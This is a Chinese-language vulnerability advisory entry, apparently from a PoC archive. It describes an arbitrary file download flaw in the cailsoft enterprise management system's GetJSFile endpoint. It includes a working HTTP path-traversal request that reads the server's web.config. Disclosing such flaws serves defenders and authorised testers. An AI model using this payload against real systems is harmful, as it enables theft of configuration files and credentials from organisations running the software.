---
title: cailsoft企业管理系统 GetJSFile 存在任意文件下载漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: cailsoft企业管理系统
published: '2024-07-19'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7572.html
biupoc_url: https://poc.biu.life/ti/ubLMcpEIkA-PHS5yadWp-TGvBdeNmGl9EesqNFqnyd-q9Ea8ZwD-kQKiDkTd4ntWCVpB4LlNUjKmP1BCTVSty1OEFwmCn_CZOvaptaqOW5eXTIhA3ZF8ZwiWLVBvIQ
references:
- https://www.ddpoc.com/DVB-2024-7572.html
---

# cailsoft企业管理系统 GetJSFile 存在任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ubLMcpEIkA-PHS5yadWp-TGvBdeNmGl9EesqNFqnyd-q9Ea8ZwD-kQKiDkTd4ntWCVpB4LlNUjKmP1BCTVSty1OEFwmCn_CZOvaptaqOW5eXTIhA3ZF8ZwiWLVBvIQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：cailsoft企业管理系统
- **收录日期**：2024-07-19
- **PoC 状态**：Public

## 描述

Cailsoft企业管理系统是一套集成了多种功能的软件系统，旨在帮助企业提高管理效率和运营效益。cailsoft企业管理系统 GetJSFile存在任意文件下载漏洞，攻击者可以通过该漏洞获取大量敏感信息。

## PoC

```http
GET /Utility/GetJSFile?filePath=../web.config HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip
Accept-Language: en
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 12_1_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3.5 Safari/605.1.15
```

独立文件：[`pocs/2024/2024_cailsoft企业管理系统-getjsfile-存在任意文件下载漏洞.http`](../../pocs/2024/2024_cailsoft企业管理系统-getjsfile-存在任意文件下载漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7572.html
